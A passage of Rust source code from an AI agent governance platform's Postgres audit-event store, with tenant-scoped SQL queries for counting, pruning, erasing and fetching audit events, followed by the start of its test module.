        let sql = format!("SELECT COUNT(*) FROM audit_events {where_clause}");
        let from_str = from.map(|d| d.to_rfc3339());
        let to_str = to.map(|d| d.to_rfc3339());
        let mut q = sqlx::query_scalar::<_, i64>(&sql);
        if let Some(v) = tenant_id {
            q = q.bind(v);
        }
        if let Some(v) = agent_id {
            q = q.bind(v);
        }
        if let Some(v) = event_type {
            q = q.bind(v);
        }
        // Bind each `event_types` entry in WHERE-push order.
        for et in event_types {
            q = q.bind(et.clone());
        }
        if let Some(ref v) = from_str {
            q = q.bind(v);
        }
        if let Some(ref v) = to_str {
            q = q.bind(v);
        }
        if let Some(v) = user_email {
            q = q.bind(v);
        }
        if let Some(v) = user_trust {
            q = q.bind(v);
        }
        if let Some(v) = resource_id {
            q = q.bind(v);
        }
        // Bind `tool` / `tool_patterns` in WHERE-push order.
        if let Some(v) = tool {
            q = q.bind(v.to_string());
        }
        for p in tool_patterns {
            q = q.bind(p.clone());
        }
        // Bind opt-in scope narrowing params.
        if let Some(v) = workspace_id {
            q = q.bind(v);
        }
        if let Some(v) = project_id {
            q = q.bind(v);
        }
        // Bind each `allowed_projects` entry in WHERE-push order.
        for p in allowed_projects {
            q = q.bind(p.clone());
        }
        // LOG-R1c — bind `decision_source` in WHERE-push order.
        if let Some(v) = decision_source {
            q = q.bind(v);
        }
        // SUC-UI-1a — bind `agent_user_id` / `session_id` in WHERE-push order.
        if let Some(v) = agent_user_id {
            q = q.bind(v);
        }
        if let Some(v) = session_id {
            q = q.bind(v);
        }
        // U2 — bind the free-text LIKE pattern in WHERE-push order.
        if let Some(ref v) = refine_text {
            q = q.bind(v.clone());
        }
        let n = q
            .fetch_one(&self.pool)
            .await
            .map_err(AgentumError::Database)?;
        Ok(n.max(0) as u64)
    }

    async fn prune_older_than(
        &self,
        days: u32,
        workspace_id: Option<&str>,
        project_id: Option<&str>,
    ) -> Result<u64, AgentumError> {
        let cutoff = chrono::Utc::now() - chrono::Duration::days(days as i64);
        let cutoff_str = cutoff.to_rfc3339();
        // The project-scoped prune route passes
        // path-derived `(workspace_id, project_id)`. We build the WHERE
        // clause defensively (string concatenation on a small, fixed set
        // of literals, no caller-supplied content interpolated) and bind
        // the values positionally so a missing-clause regression cannot
        // widen the delete past the operator's project scope.
        let mut sql = String::from("DELETE FROM audit_events WHERE ts < $1");
        let mut next_param = 2usize;
        if workspace_id.is_some() {
            sql.push_str(&format!(" AND workspace_id = ${next_param}"));
            next_param += 1;
        }
        if project_id.is_some() {
            sql.push_str(&format!(" AND project_id = ${next_param}"));
        }
        let mut q = sqlx::query(&sql).bind(&cutoff_str);
        if let Some(ws) = workspace_id {
            q = q.bind(ws.to_string());
        }
        if let Some(p) = project_id {
            q = q.bind(p.to_string());
        }
        let result = q.execute(&self.pool).await?;
        Ok(result.rows_affected())
    }

    async fn delete_tenant_events_older_than(
        &self,
        tenant_id: &str,
        older_than: DateTime<Utc>,
    ) -> Result<(), AgentumError> {
        let cutoff_str = older_than.to_rfc3339();
        sqlx::query("DELETE FROM audit_events WHERE tenant_id = $1 AND ts < $2")
            .bind(tenant_id)
            .bind(&cutoff_str)
            .execute(&self.pool)
            .await?;
        Ok(())
    }

    async fn tenant_event_count(&self, tenant_id: &str) -> Result<u64, AgentumError> {
        let n: i64 =
            sqlx::query_scalar::<_, i64>("SELECT COUNT(*) FROM audit_events WHERE tenant_id = $1")
                .bind(tenant_id)
                .fetch_one(&self.pool)
                .await
                .map_err(AgentumError::Database)?;
        Ok(n.max(0) as u64)
    }

    async fn erase_events_by_id(
        &self,
        tenant_id: &str,
        event_ids: &[String],
        columns: &[&str],
    ) -> Result<u64, AgentumError> {
        if event_ids.is_empty() || columns.is_empty() {
            return Ok(0);
        }
        for c in columns {
            // Defense in depth against accidental template injection.
            // Every canonical column is a-z + `_` — the guard is a
            // no-op for the caller-supplied whitelist but blocks any
            // future accidental caller from smuggling SQL.
            if !c.chars().all(|ch| ch.is_ascii_lowercase() || ch == '_') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid erase column: {c}"
                )));
            }
        }
        let set_clause = columns
            .iter()
            .map(|c| format!("{c} = '[ERASED]'"))
            .collect::<Vec<_>>()
            .join(", ");
        let mut placeholders: Vec<String> = Vec::with_capacity(event_ids.len());
        for i in 0..event_ids.len() {
            placeholders.push(format!("${}", i + 2));
        }
        let sql = format!(
            "UPDATE audit_events SET {set_clause} \
             WHERE tenant_id = $1 AND event_id IN ({in_list})",
            in_list = placeholders.join(","),
        );
        let mut q = sqlx::query(&sql).bind(tenant_id);
        for id in event_ids {
            q = q.bind(id);
        }
        let affected = q
            .execute(&self.pool)
            .await
            .map_err(AgentumError::Database)?
            .rows_affected();
        Ok(affected)
    }

    async fn delete_events_by_id(
        &self,
        tenant_id: &str,
        event_ids: &[String],
    ) -> Result<u64, AgentumError> {
        if event_ids.is_empty() {
            return Ok(0);
        }
        let mut placeholders: Vec<String> = Vec::with_capacity(event_ids.len());
        for i in 0..event_ids.len() {
            placeholders.push(format!("${}", i + 2));
        }
        let sql = format!(
            "DELETE FROM audit_events WHERE tenant_id = $1 AND event_id IN ({})",
            placeholders.join(",")
        );
        let mut q = sqlx::query(&sql).bind(tenant_id);
        for id in event_ids {
            q = q.bind(id);
        }
        let affected = q
            .execute(&self.pool)
            .await
            .map_err(AgentumError::Database)?
            .rows_affected();
        Ok(affected)
    }

    async fn get_event_by_id(
        &self,
        tenant_id: &str,
        event_id: &str,
    ) -> Result<Option<AuditEvent>, AgentumError> {
        // Tenant-scoped lookup. Both predicates are required: dropping the
        // tenant_id filter would let any operator resolve any tenant's
        // event by guessing UUIDs.
        let sql = format!(
            "SELECT COALESCE(event_id,'') AS event_id, event_type, ts, \
             COALESCE(tenant_id,'{sys_tid}') AS tenant_id, \
             COALESCE(agent_id,'') AS agent_id, COALESCE(session_id,'') AS session_id, \
             COALESCE(actor,'') AS actor, COALESCE(tool,'') AS tool, \
             COALESCE(resource,'') AS resource, COALESCE(outcome,'') AS outcome, \
             COALESCE(rule_id,'') AS rule_id, CAST(COALESCE(risk_score,0.0) AS DOUBLE PRECISION) AS risk_score, \
             COALESCE(detail,'{{}}') AS detail, \
             COALESCE(user_id,'') AS user_id, COALESCE(user_email,'') AS user_email, \
             COALESCE(user_trust,'') AS user_trust, COALESCE(resource_id,'') AS resource_id, \
             COALESCE(trace_id,'') AS trace_id, sequence_no, \
             COALESCE(severity,'') AS severity, COALESCE(classification,'') AS classification, \
             COALESCE(source_ip,'') AS source_ip, COALESCE(request_id,'') AS request_id, \
             COALESCE(policy_hash,'') AS policy_hash, COALESCE(advice,'') AS advice, \
             COALESCE(decision_source,'') AS decision_source, \
             COALESCE(workspace_id,'') AS workspace_id, COALESCE(project_id,'') AS project_id \
             FROM audit_events WHERE event_id = $1 AND tenant_id = $2 LIMIT 1",
            sys_tid = agentum_core::SYSTEM_TENANT_ID_STR,
        );
        #[derive(sqlx::FromRow)]
        struct AnchorRow {
            event_id: String,
            event_type: String,
            ts: String,
            tenant_id: String,
            agent_id: String,
            session_id: String,
            actor: String,
            tool: String,
            resource: String,
            outcome: String,
            rule_id: String,
            risk_score: f64,
            detail: String,
            user_id: String,
            user_email: String,
            user_trust: String,
            resource_id: String,
            trace_id: String,
            sequence_no: Option<i64>,
            severity: String,
            classification: String,
            source_ip: String,
            request_id: String,
            policy_hash: String,
            advice: String,
            decision_source: String,
            workspace_id: String,
            project_id: String,
        }
        let row_opt = sqlx::query_as::<_, AnchorRow>(&sql)
            .bind(event_id)
            .bind(tenant_id)
            .fetch_optional(&self.pool)
            .await
            .map_err(AgentumError::Database)?;
        let Some(row) = row_opt else {
            return Ok(None);
        };

        use agentum_core::models::audit::AuditEventType;
        let etype = AuditEventType::from_str(&row.event_type).map_err(AgentumError::AuditQuery)?;
        let detail: serde_json::Value = serde_json::from_str(&row.detail)
            .unwrap_or(serde_json::Value::Object(Default::default()));
        let parsed_event_id = uuid::Uuid::parse_str(&row.event_id).unwrap_or_default();
        let ts = row
            .ts
            .parse::<DateTime<Utc>>()
            .unwrap_or_else(|_| Utc::now());
        let rule_id = if row.rule_id.is_empty() {
            None
        } else {
            Some(row.rule_id)
        };

        // Surface policy_hash, advice, decision_source on
        // anchor-fetched events too. Empty `advice` string → empty Vec.
        let advice = if row.advice.is_empty() {
            Vec::new()
        } else {
            decode_advice_column(&row.advice)
        };

        Ok(Some(AuditEvent {
            event_id: parsed_event_id,
            event_type: etype,
            log_timestamp: ts,
            ts,
            tenant_id: row.tenant_id,
            // The anchor-fetch SELECT does not project
            // `target_tenant_id` (it's the by-event-id path; access is
            // already tenant-scoped by `tenant_id = $2`). Leave None.
            target_tenant_id: None,
            // Scope columns projected so callers (e.g. the per-event
            // inclusion-proof endpoint) can enforce a defence-in-depth
            // cross-project check. Empty string → None.
            workspace_id: if row.workspace_id.is_empty() {
                None
            } else {
                Some(row.workspace_id)
            },
            project_id: if row.project_id.is_empty() {
                None
            } else {
                Some(row.project_id)
            },
            agent_id: row.agent_id,
            session_id: row.session_id,
            actor: row.actor,
            tool: row.tool,
            resource: row.resource,
            outcome: row.outcome,
            // F-14 — Postgres fallback does not persist the raw outcome column;
            // it canonicalizes `outcome` on write, so there is no raw to recover.
            outcome_raw: None,
            rule_id,
            policy_hash: row.policy_hash,
            advice,
            decision_source: row.decision_source,
            risk_score: row.risk_score as f32,
            severity: if row.severity.is_empty() {
                None
            } else {
                serde_json::from_value(serde_json::Value::String(row.severity)).ok()
            },
            classification: if row.classification.is_empty() {
                None
            } else {
                serde_json::from_value(serde_json::Value::String(row.classification)).ok()
            },
            request_id: if row.request_id.is_empty() {
                None
            } else {
                Some(row.request_id)
            },
            source_ip: if row.source_ip.is_empty() {
                None
            } else {
                Some(row.source_ip)
            },
            http_context: None,
            before_value: None,
            after_value: None,
            changed_fields: None,
            operator_id: None,
            operator_email: None,
            operator_role: None,
            tags: None,
            risk_decomposition: None,
            detail,
            user_id: if row.user_id.is_empty() {
                None
            } else {
                Some(row.user_id)
            },
            user_email: if row.user_email.is_empty() {
                None
            } else {
                Some(row.user_email)
            },
            user_trust: if row.user_trust.is_empty() {
                None
            } else {
                Some(row.user_trust)
            },
            agent_user_id: None,
            user_tier: None,
            // W14: this read path does not project the MCP server id.
            mcp_server_id: None,
            resource_id: if row.resource_id.is_empty() {
                None
            } else {
                Some(row.resource_id)
            },
            trace_id: if row.trace_id.is_empty() {
                None
            } else {
                Some(row.trace_id)
            },
            span_id: None,
            parent_span_id: None,
            sequence_no: row.sequence_no.map(|s| s as u64),
            // Legacy Postgres anchor-fetch does not project these
            // ClickHouse-only columns.
            governing_revision_id: None,
            governing_revision_hash: None,
            acl_resolver_resolved_at: None,
            // Postgres anchor-fetch does not project the
            // dedicated cache/HITL columns; defaults preserve "not selected".
            hitl_grant_id: None,
            cache_hit: false,
            // eP1a: anchor-fetch does not project turn_id; default to None.
            turn_id: None,
            // eP1b: anchor-fetch does not project latency_ms; default to None.
            latency_ms: None,
            // eP1f: anchor-fetch does not project token/cost; default to None.
            prompt_tokens: None,
            completion_tokens: None,
            cost_usd: None,
            // Y06: anchor-fetch does not project pii_key_id; default to None.
            pii_key_id: None,
            field_sensitivity: std::collections::HashMap::new(),
            field_labels: std::collections::HashMap::new(),
            dimensions: std::collections::BTreeMap::new(),
        }))
    }

    async fn query_for_subject(
        &self,
        tenant_id: &str,
        candidates: &[String],
        limit: u32,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        use std::str::FromStr;
        if candidates.is_empty() {
            return Ok(Vec::new());
        }
        // Build (user_email IN (...) OR user_id IN (...) OR actor IN (...))
        // as a single WHERE clause.  Postgres requires each $N to be bound
        // exactly once, so each column's IN-list gets its own placeholder
        // range: user_email ← $2..$K+1, user_id ← $K+2..$2K+1, actor ←
        // $2K+2..$3K+1. Limit is the trailing placeholder.
        let k = candidates.len();
        let mut email_ph = Vec::with_capacity(k);
        let mut user_ph = Vec::with_capacity(k);
        let mut actor_ph = Vec::with_capacity(k);
        for i in 0..k {
            email_ph.push(format!("${}", i + 2));
            user_ph.push(format!("${}", i + 2 + k));
            actor_ph.push(format!("${}", i + 2 + 2 * k));
        }
        let limit_idx = 2 + 3 * k;
        let sql = format!(
            "SELECT COALESCE(event_id,'') AS event_id, event_type, ts, \
             COALESCE(tenant_id,'{sys_tid}') AS tenant_id, \
             COALESCE(agent_id,'') AS agent_id, COALESCE(session_id,'') AS session_id, \
             COALESCE(actor,'') AS actor, COALESCE(tool,'') AS tool, \
             COALESCE(resource,'') AS resource, COALESCE(outcome,'') AS outcome, \
             COALESCE(rule_id,'') AS rule_id, CAST(COALESCE(risk_score,0.0) AS DOUBLE PRECISION) AS risk_score, \
             COALESCE(detail,'{{}}') AS detail, \
             COALESCE(user_id,'') AS user_id, COALESCE(user_email,'') AS user_email, \
             COALESCE(user_trust,'') AS user_trust, COALESCE(resource_id,'') AS resource_id, \
             COALESCE(trace_id,'') AS trace_id, \
             sequence_no, \
             COALESCE(severity,'') AS severity, \
             COALESCE(classification,'') AS classification, \
             COALESCE(source_ip,'') AS source_ip, \
             COALESCE(request_id,'') AS request_id, \
             COALESCE(policy_hash,'') AS policy_hash, \
             COALESCE(advice,'') AS advice, \
             COALESCE(decision_source,'') AS decision_source \
             FROM audit_events \
             WHERE tenant_id = $1 AND ( \
               user_email IN ({email}) OR user_id IN ({user}) OR actor IN ({actor}) \
             ) \
             ORDER BY ts DESC LIMIT ${limit_idx}",
            sys_tid = agentum_core::SYSTEM_TENANT_ID_STR,
            email = email_ph.join(","),
            user = user_ph.join(","),
            actor = actor_ph.join(","),
        );

        #[derive(sqlx::FromRow)]
        struct AuditRow {
            event_id: String,
            event_type: String,
            ts: String,
            tenant_id: String,
            agent_id: String,
            session_id: String,
            actor: String,
            tool: String,
            resource: String,
            outcome: String,
            rule_id: String,
            risk_score: f64,
            detail: String,
            user_id: String,
            user_email: String,
            user_trust: String,
            resource_id: String,
            trace_id: String,
            sequence_no: Option<i64>,
            severity: String,
            classification: String,
            source_ip: String,
            request_id: String,
            policy_hash: String,
            advice: String,
            decision_source: String,
        }

        let mut q = sqlx::query_as::<_, AuditRow>(&sql).bind(tenant_id);
        // Bind the candidate list three times — once per IN-clause
        // (user_email, user_id, actor) — then the limit.
        for _ in 0..3 {
            for c in candidates {
                q = q.bind(c);
            }
        }
        q = q.bind(limit as i64);

        let rows = q.fetch_all(&self.pool).await?;

        let mut events = Vec::with_capacity(rows.len());
        for row in rows {
            use agentum_core::models::audit::AuditEventType;
            let etype =
                AuditEventType::from_str(&row.event_type).map_err(AgentumError::AuditQuery)?;
            let detail: serde_json::Value = serde_json::from_str(&row.detail)
                .unwrap_or(serde_json::Value::Object(Default::default()));
            let event_id = uuid::Uuid::parse_str(&row.event_id).unwrap_or_default();
            let ts = row
                .ts
                .parse::<DateTime<Utc>>()
                .unwrap_or_else(|_| Utc::now());
            let rule_id = if row.rule_id.is_empty() {
                None
            } else {
                Some(row.rule_id)
            };
            // Surface decision-trace fields.
            let advice = if row.advice.is_empty() {
                Vec::new()
            } else {
                decode_advice_column(&row.advice)
            };
            events.push(AuditEvent {
                event_id,
                event_type: etype,
                log_timestamp: ts,
                ts,
                tenant_id: row.tenant_id,
                // `query_for_subject` projects only subject-rights
                // columns; cross-tenant attribution is exposed via the
                // trait `query` method instead.
                target_tenant_id: None,
                // Legacy Postgres path; scope columns not projected.
                workspace_id: None,
                project_id: None,
                agent_id: row.agent_id,
                session_id: row.session_id,
                actor: row.actor,
                tool: row.tool,
                resource: row.resource,
                outcome: row.outcome,
                // F-14 — Postgres fallback does not persist the raw outcome
                // column; it canonicalizes `outcome` on write.
                outcome_raw: None,
                rule_id,
                policy_hash: row.policy_hash,
                advice,
                decision_source: row.decision_source,
                risk_score: row.risk_score as f32,
                severity: if row.severity.is_empty() {
                    None
                } else {
                    serde_json::from_value(serde_json::Value::String(row.severity)).ok()
                },
                classification: if row.classification.is_empty() {
                    None
                } else {
                    serde_json::from_value(serde_json::Value::String(row.classification)).ok()
                },
                request_id: if row.request_id.is_empty() {
                    None
                } else {
                    Some(row.request_id)
                },
                source_ip: if row.source_ip.is_empty() {
                    None
                } else {
                    Some(row.source_ip)
                },
                http_context: None,
                before_value: None,
                after_value: None,
                changed_fields: None,
                operator_id: None,
                operator_email: None,
                operator_role: None,
                tags: None,
                risk_decomposition: None,
                detail,
                user_id: if row.user_id.is_empty() {
                    None
                } else {
                    Some(row.user_id)
                },
                user_email: if row.user_email.is_empty() {
                    None
                } else {
                    Some(row.user_email)
                },
                user_trust: if row.user_trust.is_empty() {
                    None
                } else {
                    Some(row.user_trust)
                },
                agent_user_id: None,
                user_tier: None,
                // W14: this read path does not project the MCP server id.
                mcp_server_id: None,
                resource_id: if row.resource_id.is_empty() {
                    None
                } else {
                    Some(row.resource_id)
                },
                trace_id: if row.trace_id.is_empty() {
                    None
                } else {
                    Some(row.trace_id)
                },
                span_id: None,
                parent_span_id: None,
                sequence_no: row.sequence_no.map(|s| s as u64),
                // Legacy Postgres subject-rights path doesn't
                // project these columns.
                governing_revision_id: None,
                governing_revision_hash: None,
                acl_resolver_resolved_at: None,
                // subject-rights export does not project
                // the cache/HITL columns either; defaults match the
                // "not selected" convention used above.
                hitl_grant_id: None,
                cache_hit: false,
                // eP1a: subject-rights export does not project turn_id; None.
                turn_id: None,
                // eP1b: subject-rights export does not project latency_ms; None.
                latency_ms: None,
                // eP1f: subject-rights export does not project token/cost; None.
                prompt_tokens: None,
                completion_tokens: None,
                cost_usd: None,
                // Y06: subject-rights export does not project pii_key_id;
                // default to None.
                pii_key_id: None,
                field_sensitivity: std::collections::HashMap::new(),
                field_labels: std::collections::HashMap::new(),
                dimensions: std::collections::BTreeMap::new(),
            });
        }
        Ok(events)
    }

    async fn query_timeline(
        &self,
        tenant_id: &str,
        agent_id: Option<&str>,
        from: DateTime<Utc>,
        to: DateTime<Utc>,
        bucket: TimelineBucketWidth,
        allowed_projects: &[String],
    ) -> Result<Vec<TimelineBucket>, AgentumError> {
        // Postgres-dialect SQL — preserved verbatim from the original
        // `timeline_audit` / `timeline_cross_workspace` handlers so the
        // dev/test backend keeps producing the exact same buckets. The
        // `bucket` granularity is a typed enum (never operator string), so
        // its `pg_unit()` literal is safe to embed.
        let unit = bucket.pg_unit();
        let from_str = from.to_rfc3339();
        let to_str = to.to_rfc3339();

        // `allowed_projects` (when non-empty) → `AND project_id IN (...)`.
        // Empty slice means no project predicate. Ids are bound positionally
        // after the fixed binds (3 without agent_id, 4 with).
        let project_clause = if allowed_projects.is_empty() {
            String::new()
        } else {
            let base = if agent_id.is_some() { 4 } else { 3 };
            let placeholders: Vec<String> = (0..allowed_projects.len())
                .map(|i| format!("${}", base + i + 1))
                .collect();
            format!(" AND project_id IN ({})", placeholders.join(","))
        };

        #[derive(sqlx::FromRow)]
        struct Row {
            bucket: String,
            events: i64,
            avg_risk: f64,
            denies: i64,
            data_redacted: i64,
        }

        let select = format!(
            "SELECT date_trunc('{unit}', ts::timestamptz)::text AS bucket, \
             COUNT(*) AS events, \
             COALESCE(AVG(risk_score), 0.0) AS avg_risk, \
             COALESCE(SUM(CASE WHEN outcome = 'blocked' THEN 1 ELSE 0 END), 0) AS denies, \
             COALESCE(SUM(CASE WHEN event_type = 'data_redacted' THEN 1 ELSE 0 END), 0) AS data_redacted \
             FROM audit_events "
        );

        let rows: Vec<Row> = if let Some(aid) = agent_id {
            let sql = format!(
                "{select}WHERE tenant_id = $1 AND agent_id = $2 AND ts >= $3 AND ts <= $4{project_clause} \
                 AND {SQL_NOT_SIMULATION} \
                 GROUP BY 1 ORDER BY 1 ASC LIMIT 720"
            );
            let mut q = sqlx::query_as(&sql)
                .bind(tenant_id)
                .bind(aid)
                .bind(&from_str)
                .bind(&to_str);
            for v in allowed_projects {
                q = q.bind(v);
            }
            q.fetch_all(&self.pool).await?
        } else {
            let sql = format!(
                "{select}WHERE tenant_id = $1 AND ts >= $2 AND ts <= $3{project_clause} \
                 AND {SQL_NOT_SIMULATION} \
                 GROUP BY 1 ORDER BY 1 ASC LIMIT 720"
            );
            let mut q = sqlx::query_as(&sql)
                .bind(tenant_id)
                .bind(&from_str)
                .bind(&to_str);
            for v in allowed_projects {
                q = q.bind(v);
            }
            q.fetch_all(&self.pool).await?
        };

        Ok(rows
            .into_iter()
            .map(|r| TimelineBucket {
                bucket: r.bucket,
                events: r.events,
                avg_risk: r.avg_risk,
                denies: r.denies,
                data_redacted: r.data_redacted,
            })
            .collect())
    }

    async fn query_session_events(
        &self,
        session_id: &str,
        after: Option<&str>,
        limit: i64,
    ) -> Result<Vec<SessionAuditEvent>, AgentumError> {
        #[derive(sqlx::FromRow)]
        struct Row {
            event_id: String,
            event_type: String,
            ts: String,
            agent_id: String,
            session_id: String,
            actor: String,
            tool: String,
            resource: String,
            outcome: String,
            rule_id: String,
            risk_score: f64,
            detail: String,
        }

        let rows: Vec<Row> = if let Some(after_id) = after {
            sqlx::query_as(
                r#"SELECT COALESCE(event_id,'') AS event_id, event_type, ts,
                          COALESCE(agent_id,'') AS agent_id, COALESCE(session_id,'') AS session_id,
                          COALESCE(actor,'') AS actor, COALESCE(tool,'') AS tool,
                          COALESCE(resource,'') AS resource, COALESCE(outcome,'') AS outcome,
                          COALESCE(rule_id,'') AS rule_id,
                          CAST(COALESCE(risk_score,0.0) AS DOUBLE PRECISION) AS risk_score,
                          COALESCE(detail,'{}') AS detail
                   FROM audit_events
                   WHERE session_id = $1
                     AND event_id > $2
                   ORDER BY ts ASC, event_id ASC
                   LIMIT $3"#,
            )
            .bind(session_id)
            .bind(after_id)
            .bind(limit)
            .fetch_all(&self.pool)
            .await?
        } else {
            sqlx::query_as(
                r#"SELECT COALESCE(event_id,'') AS event_id, event_type, ts,
                          COALESCE(agent_id,'') AS agent_id, COALESCE(session_id,'') AS session_id,
                          COALESCE(actor,'') AS actor, COALESCE(tool,'') AS tool,
                          COALESCE(resource,'') AS resource, COALESCE(outcome,'') AS outcome,
                          COALESCE(rule_id,'') AS rule_id,
                          CAST(COALESCE(risk_score,0.0) AS DOUBLE PRECISION) AS risk_score,
                          COALESCE(detail,'{}') AS detail
                   FROM audit_events
                   WHERE session_id = $1
                   ORDER BY ts ASC, event_id ASC
                   LIMIT $2"#,
            )
            .bind(session_id)
            .bind(limit)
            .fetch_all(&self.pool)
            .await?
        };

        Ok(rows
            .into_iter()
            .map(|r| SessionAuditEvent {
                event_id: r.event_id,
                event_type: r.event_type,
                ts: r.ts,
                agent_id: r.agent_id,
                session_id: r.session_id,
                actor: r.actor,
                tool: r.tool,
                resource: r.resource,
                outcome: r.outcome,
                rule_id: r.rule_id,
                risk_score: r.risk_score,
                detail: r.detail,
            })
            .collect())
    }

    async fn query_session_cost_details(
        &self,
        session_id: &str,
        tenant_id: Option<&str>,
    ) -> Result<Vec<String>, AgentumError> {
        let rows: Vec<(String,)> = match tenant_id {
            Some(tenant) => {
                sqlx::query_as(
                    "SELECT COALESCE(detail,'{}') AS detail FROM audit_events \
                     WHERE session_id = $1 AND tenant_id = $2 \
                       AND event_type = 'llm_call' AND outcome = 'usage'",
                )
                .bind(session_id)
                .bind(tenant)
                .fetch_all(&self.pool)
                .await?
            }
            None => {
                sqlx::query_as(
                    "SELECT COALESCE(detail,'{}') AS detail FROM audit_events \
                     WHERE session_id = $1 AND event_type = 'llm_call' AND outcome = 'usage'",
                )
                .bind(session_id)
                .fetch_all(&self.pool)
                .await?
            }
        };
        Ok(rows.into_iter().map(|(d,)| d).collect())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use agentum_core::models::audit::{AuditEvent, AuditEventType};

    // ── posture-series lane classification (2026-06-20 truth-bug fix) ────────
    //
    // These assert the SQL `sumIf(...)` predicates in `POSTURE_LANE_SELECT`
    // without a live ClickHouse. Post-F-14 the lanes key on the canonical
    // vocabulary: a denial is `outcome='blocked'` (legacy `deny` + R22 fence
    // `blocked` both canonicalize to it), a masked turn is `outcome='filtered'`,
    // and the clean lane keys positively on `outcome='allowed'`.

    /// U2 fix round 1 — endpoint substring searches carry the execution cap;
    /// plain reads do not.
    #[test]
    fn endpoint_substring_search_is_time_capped() {
        let plain = EndpointEventFilter::default();
        assert_eq!(endpoint_substring_settings(&plain), "");
        let search = EndpointEventFilter {
            payload_substr: Some("curl".into()),
            ..EndpointEventFilter::default()
        };
        assert!(endpoint_substring_settings(&search).contains("max_execution_time"));
    }

    #[test]
    fn posture_lane_select_counts_blocked_as_deny() {
        // deny predicate keys on the canonical 'blocked' leaf.
        assert!(
            POSTURE_LANE_SELECT.contains("sumIf(1, outcome = 'blocked') AS deny"),
            "deny lane must count canonical 'blocked'; got: {POSTURE_LANE_SELECT}"
        );
    }

    #[test]
    fn posture_lane_select_has_distinct_masked_lane() {
        assert!(
            POSTURE_LANE_SELECT.contains("sumIf(1, outcome IN ('filtered')) AS masked"),
            "masked lane must count 'filtered'; got: {POSTURE_LANE_SELECT}"
        );
    }

    #[test]
    fn posture_lane_select_ok_is_canonical_allowed() {
        // The ok lane must key positively on canonical 'allowed' — NOT
        // "everything that is not deny/filtered" — so observe/hold/error/alert
        // rows no longer paint green.
        assert!(
            POSTURE_LANE_SELECT.contains("sumIf(1, outcome = 'allowed'"),
            "ok lane must count canonical 'allowed'; got: {POSTURE_LANE_SELECT}"
        );
    }

    async fn test_store() -> (DbAuditStore, sqlx::AnyPool) {
        sqlx::any::install_default_drivers();
        let db_url = std::env::var("TEST_DATABASE_URL").unwrap_or_else(|_| {
            "postgres://agentum:agentum_secret@localhost:5432/agentum".to_string()
        });
        let pool = sqlx::any::AnyPoolOptions::new()
            .max_connections(1)
            .connect(&db_url)
            .await
            .unwrap();
        // Create an isolated schema for this test run
        let schema = format!("test_{}", uuid::Uuid::new_v4().simple());
        sqlx::query(&format!("CREATE SCHEMA IF NOT EXISTS \"{schema}\""))
            .execute(&pool)
            .await
            .unwrap();
        sqlx::query(&format!("SET search_path TO \"{schema}\""))
            .execute(&pool)
            .await
            .unwrap();
        sqlx::query(&format!(
            "CREATE TABLE IF NOT EXISTS audit_events (
                event_id TEXT PRIMARY KEY,
                event_type TEXT NOT NULL,
                ts TEXT NOT NULL DEFAULT CURRENT_TIMESTAMP,
                tenant_id TEXT NOT NULL DEFAULT '{}',
                agent_id TEXT,
                session_id TEXT,
                actor TEXT,
                tool TEXT,
                resource TEXT,
                outcome TEXT,
                rule_id TEXT,
                risk_score REAL DEFAULT 0.0,
                detail TEXT DEFAULT '{{}}',
                user_id TEXT,
                user_email TEXT,
                user_trust TEXT CHECK (user_trust IN ('trusted', 'verified', 'service')),
                resource_id TEXT,
                trace_id TEXT,
                sequence_no BIGINT,
                log_timestamp TEXT,
                severity TEXT,
                classification TEXT,
                source_ip TEXT,
                request_id TEXT,
                http_context TEXT,
                before_value TEXT,
                after_value TEXT,
                changed_fields TEXT,
                operator_email TEXT,
                operator_role TEXT,
                tags TEXT,
                agent_user_id TEXT,
                policy_hash TEXT NOT NULL DEFAULT '',
                advice TEXT NOT NULL DEFAULT '',
                decision_source TEXT NOT NULL DEFAULT '',
                target_tenant_id TEXT NOT NULL DEFAULT '',
                operator_id TEXT,
                span_id TEXT,
                parent_span_id TEXT,
                risk_decomposition TEXT
            )",
            agentum_core::SYSTEM_TENANT_ID_STR,
        ))
        .execute(&pool)
        .await
        .unwrap();
        sqlx::query("CREATE UNIQUE INDEX IF NOT EXISTS idx_audit_events_tenant_sequence ON audit_events (tenant_id, sequence_no) WHERE sequence_no IS NOT NULL")
            .execute(&pool)
            .await
            .unwrap();
        (DbAuditStore::new(pool.clone()), pool)
    }

    fn ev(agent_id: &str, etype: AuditEventType) -> AuditEvent {
        AuditEvent {
            agent_id: agent_id.to_string(),
            event_type: etype,
            ..AuditEvent::default()
        }
    }

    #[tokio::test]
    async fn write_and_query_by_agent() {
        let (store, _) = test_store().await;
        store
            .write_batch(&[ev("agent-a", AuditEventType::SessionStarted)])
            .await
            .unwrap();
        store
            .write_batch(&[ev("agent-b", AuditEventType::PolicyDeny)])
            .await
            .unwrap();

        let results = store
            .query(
                None,
                Some("agent-a"),
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                // LOG-R1c — no facet filter in this test call.
                None,
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(results.len(), 1);
        assert_eq!(results[0].agent_id, "agent-a");
    }

    // LOG-R1b: the Postgres write path persists span_id / parent_span_id but
    // the read path used to hardcode them to None, so the audit API surfaced
    // null trace-tree ids. Assert they now round-trip through `query`.
    #[tokio::test]
    async fn query_reads_back_span_ids() {
        let (store, _) = test_store().await;
        let mut event = ev("agent-span", AuditEventType::PolicyDeny);
        event.span_id = Some("0123456789abcdef".into());
        event.parent_span_id = Some("fedcba9876543210".into());
        store.write_batch(&[event]).await.unwrap();

        let results = store
            .query(
                None,
                Some("agent-span"),
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                // LOG-R1c — no facet filter in this test call.
                None,
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(results.len(), 1);
        assert_eq!(results[0].span_id.as_deref(), Some("0123456789abcdef"));
        assert_eq!(
            results[0].parent_span_id.as_deref(),
            Some("fedcba9876543210")
        );
    }

    #[tokio::test]
    async fn query_by_event_type() {
        let (store, _) = test_store().await;
        store
            .write_batch(&[
                ev("a", AuditEventType::PolicyAllow),
                ev("a", AuditEventType::PolicyDeny),
